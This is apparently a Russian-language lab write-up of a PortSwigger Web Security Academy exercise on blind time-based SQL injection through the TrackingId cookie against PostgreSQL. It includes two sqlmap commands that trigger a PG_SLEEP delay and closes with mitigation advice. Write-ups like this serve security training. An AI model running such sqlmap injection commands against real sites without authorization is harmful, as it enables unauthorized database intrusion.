# PortSwigger Lab: Blind SQL Injection with Time Delays (SQLmap)

## Challenge Description
- Платформа: PortSwigger Web Security Academy
- Категория: SQL Injection (Blind)
- Сложность: Practitioner
- Цель: Вызвать задержку ответа сервера в 10 секунд через уязвимость слепой SQL-инъекции.

## Анализ уязвимости
Приложение использует cookie `TrackingId` для аналитики и выполняет SQL-запрос с его значением. Результаты запроса не отображаются, и приложение не реагирует на ошибки. Однако запрос выполняется синхронно, поэтому можно использовать time-based инъекцию для вызова задержки. СУБД — PostgreSQL.

## Шаги эксплуатации
1. Запрос был перехвачен в Burp Suite, и параметр `TrackingId` был протестирован с помощью sqlmap.
2. Команда для обнаружения инъекции (с указанием параметра и СУБД):
   ```bash
   sqlmap -u "https://<LAB_URL>/filter?category=Pets" --cookie="TrackingId=<VALUE>; session=<SESSION>" -p "TrackingId" --batch --dbms=PostgreSQL --technique=T
   ```
3. Sqlmap обнаружил инъекцию и сгенерировал payload с `PG_SLEEP(5)`.
4. Для решения лабы (требуется задержка 10 секунд) была запущена команда с флагом `--time-sec=10`:
   ```bash
   sqlmap -u "https://<LAB_URL>/filter?category=Pets" --cookie="TrackingId=<VALUE>; session=<SESSION>" -p "TrackingId" --batch --dbms=PostgreSQL --technique=T --time-sec=10
   ```
5. Сервер ответил с задержкой 10 секунд, лаба засчитана.

## Evidence

### Обнаружение инъекции
![SQLmap Blind Detection](/sqlmap/screenshots/07-blind-detection.png)

### Лаба решена
![Lab Solved](/sqlmap/screenshots/08-blind-solved.png)

## Mitigation
Для предотвращения слепых SQL-инъекций необходимо использовать параметризованные запросы (Prepared Statements) для всех взаимодействий с базой данных, включая обработку cookie. Также рекомендуется ограничить права пользователя БД и внедрить WAF для обнаружения аномальных задержек.